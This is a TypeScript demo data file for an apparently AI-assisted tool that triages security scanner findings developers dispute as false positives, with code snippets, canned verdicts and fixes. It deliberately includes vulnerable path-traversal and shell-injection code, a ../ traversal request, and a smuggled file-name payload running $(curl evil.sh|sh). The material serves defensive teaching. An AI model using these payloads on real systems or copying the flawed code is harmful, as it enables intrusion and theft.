// Demo data: small sample services written for this demo (no real company code).
// Each AV ID is one scanner finding that the dev team has claimed is a false positive.

export type Scanner = "Code scan (SAST)" | "Open-source scan (SCA)" | "Secrets scan";
export type Severity = "low" | "medium" | "high" | "critical";
export type VerdictKind = "false_positive" | "true_positive" | "needs_human";

export type Evidence = { claim: string; code_reference: string };

export type AiVerdict = {
  verdict: VerdictKind;
  confidence: number;
  summary: string;
  evidence: Evidence[];
  remediation: string;
  jira_comment: string;
};

export type FixCheck = {
  fixed: boolean;
  confidence: number;
  summary: string;
  remaining_risks: string[];
  jira_comment: string;
};

export type AV = {
  id: string;
  scanner: Scanner;
  ruleId: string;
  title: string;
  cwe: string;
  severity: Severity;
  file: string;
  line: number;
  code: string;
  devClaim: string;
  // Used only if the AI service is unreachable, so a live demo never stalls.
  offline: AiVerdict;
  fixedCode?: string;
  offlineFix?: FixCheck;
};

export type Ticket = {
  id: string;
  app: string;
  release: string;
  note?: string;
  avs: AV[];
};

const sqlAv = (id: string): AV => ({
  id,
  scanner: "Code scan (SAST)",
  ruleId: "sql-injection-template-literal",
  title: "SQL injection: user input in SQL string",
  cwe: "CWE-89",
  severity: "medium",
  file: "src/reports/repository.js",
  line: 9,
  code: `const SORTABLE = ['created_at', 'amount', 'status'];

async function listPayments(merchantId, sortBy = 'created_at') {
  if (!SORTABLE.includes(sortBy)) {
    throw new BadRequest('invalid sort column');
  }
  // column names cannot be bound as parameters, so the column is interpolated
  const sql = \`SELECT id, amount, status FROM payments
               WHERE merchant_id = $1
               ORDER BY \${sortBy} DESC LIMIT 100\`;
  return db.query(sql, [merchantId]);
}`,
  devClaim:
    "sortBy is checked against a fixed allowlist before it is used, and merchantId is passed as a bound parameter.",
  offline: {
    verdict: "false_positive",
    confidence: 0.93,
    summary:
      "The only interpolated value is sortBy, and it can only be one of three hard-coded column names. merchantId is bound as $1.",
    evidence: [
      { claim: "sortBy is restricted to a fixed allowlist", code_reference: "lines 1 and 4-6: SORTABLE.includes(sortBy) else throw" },
      { claim: "User-controlled merchantId is parameterised", code_reference: "lines 9 and 11: WHERE merchant_id = $1 with [merchantId]" },
    ],
    remediation: "",
    jira_comment:
      "False positive. The interpolated ORDER BY column is limited to an allowlist (created_at, amount, status) and merchantId is a bound parameter. No injection path. OK to merge.",
  },
});

const xssAv = (id: string): AV => ({
  id,
  scanner: "Code scan (SAST)",
  ruleId: "reflected-xss-template-output",
  title: "Cross-site scripting: user data rendered in template",
  cwe: "CWE-79",
  severity: "medium",
  file: "views/receipt.ejs",
  line: 2,
  code: `<h2>Receipt for <%= order.customerName %></h2>
<p>Amount: <%= formatMoney(order.amount, order.currency) %></p>
<p>Reference: <%= order.reference %></p>`,
  devClaim:
    "EJS <%= %> HTML-escapes output by default. We never use the raw <%- %> tag in this template.",
  offline: {
    verdict: "false_positive",
    confidence: 0.9,
    summary:
      "Every value is rendered with <%= %>, which EJS HTML-escapes. There is no raw <%- %> output in the template.",
    evidence: [
      { claim: "All outputs use the escaping tag", code_reference: "lines 1-3: <%= ... %>" },
      { claim: "No unescaped output", code_reference: "no <%- %> anywhere in the snippet" },
    ],
    remediation: "",
    jira_comment:
      "False positive. All three values use EJS's escaping tag (<%= %>), so HTML in customerName or reference is rendered as text. OK to merge.",
  },
});

export const TICKETS: Ticket[] = [
  {
    id: "JIRA-4812",
    app: "checkout-service",
    release: "Release 2.4.0",
    avs: [
      sqlAv("AV-10421"),
      {
        id: "AV-10422",
        scanner: "Secrets scan",
        ruleId: "generic-api-key",
        title: "Hard-coded API key",
        cwe: "CWE-798",
        severity: "medium",
        file: "test/fixtures/payment-gateway.test.js",
        line: 2,
        code: `// Test fixture: the gateway client is fully mocked in this suite.
const FAKE_GATEWAY_KEY = 'sk_test_PLACEHOLDER_NOT_A_REAL_KEY_0000';

jest.mock('../../src/gateway/client');

test('charges are retried once on timeout', async () => {
  const client = new GatewayClient({ apiKey: FAKE_GATEWAY_KEY });
  await expect(client.charge(500)).resolves.toBeDefined();
});`,
        devClaim:
          "This is a placeholder string in a test where the gateway client is mocked. It is never sent to a real gateway.",
        offline: {
          verdict: "false_positive",
          confidence: 0.88,
          summary:
            "The value is an obvious placeholder in a test file, and the client that would use it is mocked with jest.mock.",
          evidence: [
            { claim: "Value is a labelled placeholder, not key material", code_reference: "line 2: 'sk_test_PLACEHOLDER_NOT_A_REAL_KEY_0000'" },
            { claim: "The gateway client is mocked in this suite", code_reference: "line 4: jest.mock('../../src/gateway/client')" },
          ],
          remediation: "",
          jira_comment:
            "False positive. The flagged string is a placeholder in a test fixture and the gateway client is mocked, so it is never used as a credential. Optional: add the path to the secrets-scan allowlist.",
        },
      },
      {
        id: "AV-10423",
        scanner: "Open-source scan (SCA)",
        ruleId: "CVE-2021-23337",
        title: "lodash 4.17.20: command injection via _.template",
        cwe: "CWE-94",
        severity: "high",
        file: "package.json",
        line: 14,
        code: `package.json
  "lodash": "4.17.20"

Every use of lodash in src/ (repository search):
  src/utils/config.js:3    const get = require('lodash/get');
  src/utils/config.js:14   return get(settings, path, fallback);
  src/orders/merge.js:2    const { merge } = require('lodash');
  src/orders/merge.js:9    return merge({}, defaults, overrides);`,
        devClaim:
          "We only use lodash get and merge. The vulnerable function (_.template) is never called.",
        offline: {
          verdict: "false_positive",
          confidence: 0.86,
          summary:
            "CVE-2021-23337 affects _.template. The repository only calls get and merge, so the vulnerable function is not reachable from this code.",
          evidence: [
            { claim: "Vulnerable function is _.template", code_reference: "CVE-2021-23337 advisory" },
            { claim: "Only get and merge are used", code_reference: "config.js:3,14 and merge.js:2,9" },
          ],
          remediation:
            "Even if unreachable, upgrade lodash to 4.17.21 in the next release to clear the finding permanently.",
          jira_comment:
            "Likely false positive: _.template is not used. Because this is a high-severity finding, AppSec must confirm. Recommend upgrading lodash to 4.17.21 regardless.",
        },
      },
      xssAv("AV-10424"),
      {
        id: "AV-10425",
        scanner: "Code scan (SAST)",
        ruleId: "path-traversal-sendfile",
        title: "Path traversal: user input in file path",
        cwe: "CWE-22",
        severity: "high",
        file: "src/invoices/download.js",
        line: 8,
        code: `const INVOICE_DIR = path.join(__dirname, '../../storage/invoices');

router.get('/invoices/download', requireAuth, (req, res) => {
  const file = req.query.file;
  if (!file.endsWith('.pdf')) {
    return res.status(400).send('Only PDF files');
  }
  res.sendFile(path.join(INVOICE_DIR, file));
});`,
        devClaim: "We only allow .pdf files, so users cannot download anything else.",
        offline: {
          verdict: "true_positive",
          confidence: 0.95,
          summary:
            "The extension check does not stop '../'. A request like ?file=../../other-merchant/inv_991.pdf escapes INVOICE_DIR and returns another merchant's invoice. There is also no ownership check.",
          evidence: [
            { claim: "User input goes straight into the path", code_reference: "lines 4 and 8: path.join(INVOICE_DIR, file)" },
            { claim: "Only the extension is validated", code_reference: "line 5: file.endsWith('.pdf')" },
            { claim: "No check that the invoice belongs to the caller", code_reference: "lines 3-9: requireAuth only" },
          ],
          remediation:
            "Take path.basename of the input, allow only [A-Za-z0-9_-]+.pdf, look the invoice up and check it belongs to req.user's merchant, and confirm the resolved path stays inside INVOICE_DIR.",
          jira_comment:
            "True positive. The developer's evidence is not sufficient: the .pdf check does not prevent '../' traversal, so ?file=../../<other-merchant>/x.pdf returns another merchant's invoice. Please remediate: basename + strict filename pattern + ownership check + resolved-path check.",
        },
        fixedCode: `const INVOICE_DIR = path.resolve(__dirname, '../../storage/invoices');

router.get('/invoices/download', requireAuth, async (req, res) => {
  const name = path.basename(String(req.query.file || ''));
  if (!/^[A-Za-z0-9_-]+\\.pdf$/.test(name)) {
    return res.status(400).send('Invalid file name');
  }
  const invoice = await Invoices.findByFile(name);
  if (!invoice || invoice.merchantId !== req.user.merchantId) {
    return res.sendStatus(404);
  }
  const fullPath = path.resolve(INVOICE_DIR, name);
  if (!fullPath.startsWith(INVOICE_DIR + path.sep)) {
    return res.sendStatus(400);
  }
  res.sendFile(fullPath);
});`,
        offlineFix: {
          fixed: true,
          confidence: 0.92,
          summary:
            "basename removes directory parts, the regex allows only simple .pdf names, the ownership check stops cross-merchant access, and the resolved-path check is a second guard.",
          remaining_risks: ["Make sure Invoices.findByFile uses a parameterised query."],
          jira_comment:
            "Fix verified. Traversal is blocked (basename + strict pattern + resolved-path check) and access is limited to the caller's merchant. OK to resolve.",
        },
      },
    ],
  },
  {
    id: "JIRA-4830",
    app: "ledger-api",
    release: "Release 1.9.0",
    avs: [
      {
        id: "AV-20117",
        scanner: "Code scan (SAST)",
        ruleId: "command-injection-exec",
        title: "OS command injection: user input in shell command",
        cwe: "CWE-78",
        severity: "critical",
        file: "src/statements/thumbnail.js",
        line: 6,
        code: `const { exec } = require('child_process');

function makeThumbnail(upload, done) {
  // upload.originalname is the file name sent by the user's browser
  const out = \`/tmp/thumbs/\${Date.now()}.png\`;
  exec(\`convert "uploads/\${upload.originalname}[0]" -resize 200x200 "\${out}"\`, done);
}`,
        devClaim: "The file name is wrapped in double quotes, so it is safe.",
        offline: {
          verdict: "true_positive",
          confidence: 0.96,
          summary:
            "Double quotes do not stop shell injection: a file name containing \" or $(...) breaks out and runs commands. The user controls originalname.",
          evidence: [
            { claim: "User-controlled value in a shell string", code_reference: "lines 4 and 6: upload.originalname inside exec(...)" },
            { claim: "exec runs through a shell", code_reference: "line 1 and 6: child_process.exec" },
          ],
          remediation:
            "Use execFile('convert', [upload.path + '[0]', '-resize', '200x200', out]) with the server-generated upload.path, never the user's file name.",
          jira_comment:
            "True positive (critical). Quoting does not prevent injection; a name like a\"$(curl evil.sh|sh)\".pdf executes commands. Replace exec with execFile and an argument array, and use the server-side upload path.",
        },
        fixedCode: `const { execFile } = require('child_process');

function makeThumbnail(upload, done) {
  const out = \`/tmp/thumbs/\${Date.now()}.png\`;
  // upload.path is generated by the server (multer), not by the user
  execFile('convert', [\`\${upload.path}[0]\`, '-resize', '200x200', out], done);
}`,
        offlineFix: {
          fixed: true,
          confidence: 0.94,
          summary:
            "execFile does not use a shell and the arguments are passed as an array; the user's file name is no longer used.",
          remaining_risks: ["Keep ImageMagick patched and restrict its policy.xml for untrusted files."],
          jira_comment:
            "Fix verified. No shell is involved (execFile with an argument array) and the user-supplied file name is no longer used. OK to resolve.",
        },
      },
      {
        id: "AV-20118",
        scanner: "Code scan (SAST)",
        ruleId: "weak-hash-md5",
        title: "Weak cryptographic hash (MD5)",
        cwe: "CWE-328",
        severity: "low",
        file: "src/cache/keys.js",
        line: 4,
        code: `const crypto = require('crypto');

// Cache key for rendered statement pages. Not used for passwords, tokens or signatures.
function pageCacheKey(accountId, month, locale) {
  return crypto.createHash('md5').update(\`\${accountId}:\${month}:\${locale}\`).digest('hex');
}`,
        devClaim: "MD5 is only used to build a cache key, not for anything security-related.",
        offline: {
          verdict: "false_positive",
          confidence: 0.9,
          summary:
            "MD5 is used to derive a cache key from non-secret values. Collision resistance does not protect anything here.",
          evidence: [
            { claim: "Hash output is only a cache key", code_reference: "lines 3-5: pageCacheKey(...)" },
            { claim: "Inputs are not secrets", code_reference: "line 5: accountId, month, locale" },
          ],
          remediation: "",
          jira_comment:
            "False positive. MD5 is used only to name cache entries from non-secret values; it is not used for passwords, tokens or signatures. OK to merge.",
        },
      },
      {
        id: "AV-20119",
        scanner: "Secrets scan",
        ruleId: "aws-access-key",
        title: "AWS access key in repository",
        cwe: "CWE-798",
        severity: "high",
        file: "docs/SETUP.md",
        line: 6,
        code: `## Configure AWS locally
Copy the example below into ~/.aws/credentials and replace it with your own keys:

[default]
aws_access_key_id = AKIAIOSFODNN7EXAMPLE
aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY`,
        devClaim: "These are AWS's own documentation example keys, not real credentials.",
        offline: {
          verdict: "false_positive",
          confidence: 0.9,
          summary:
            "AKIAIOSFODNN7EXAMPLE and the matching secret are the example keys published in AWS's documentation, used here in a setup guide.",
          evidence: [
            { claim: "Key ID is AWS's published example", code_reference: "line 5: AKIAIOSFODNN7EXAMPLE" },
            { claim: "Context is documentation telling users to replace it", code_reference: "line 2: 'replace it with your own keys'" },
          ],
          remediation: "",
          jira_comment:
            "Likely false positive: these are AWS's documented example keys in a setup guide. Because this is a high-severity secrets finding, AppSec must confirm.",
        },
      },
    ],
  },
  {
    id: "JIRA-4877",
    app: "checkout-service",
    release: "Release 2.4.1 (re-scan)",
    note: "The scanner re-reported two findings from Release 2.4.0 under new AV IDs. Same code, same fingerprint.",
    avs: [sqlAv("AV-10530"), xssAv("AV-10531")],
  },
];

export function findAv(avId: string): { ticket: Ticket; av: AV } | null {
  for (const ticket of TICKETS) {
    const av = ticket.avs.find((a) => a.id === avId);
    if (av) return { ticket, av };
  }
  return null;
}
